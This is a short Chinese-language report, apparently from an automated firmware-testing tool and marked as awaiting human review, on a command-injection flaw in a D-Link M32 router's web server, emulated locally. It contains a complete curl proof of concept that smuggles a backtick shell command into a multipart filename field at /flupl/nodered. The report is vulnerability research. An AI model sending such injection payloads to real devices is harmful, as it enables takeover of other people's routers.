# 动态验证（待人工复核）

- 目标：`/home/vboxuser/cross-fw/dlink-m32/rootfs/usr/bin/httpd`
- 架构 / 运行时：aarch64 / chroot+qemu-aarch64
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 4 · `sub_419930` → system[ci]

- 结论：**动态确认（命令执行）**
- 源：multipart_filename(filename) · via `(const char *)(a1 + 0x5D9)` · 端点 `/flupl/nodered`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `module` = `x.tar.gz'touch…（44B）` | 命令已执行 | 退出码 0x00000000 |

```
curl -sS -X POST "http://127.0.0.1:80/flupl/nodered" -H "Host: 127.0.0.1:80" -H "Content-Type: multipart/form-data; boundary=----mangoBoundary42" -H "Connection: close" --data "module=x.tar.gz%60touch%24%7BIFS%7Ddlink_dyn_proof%60x.tar.gz"
```

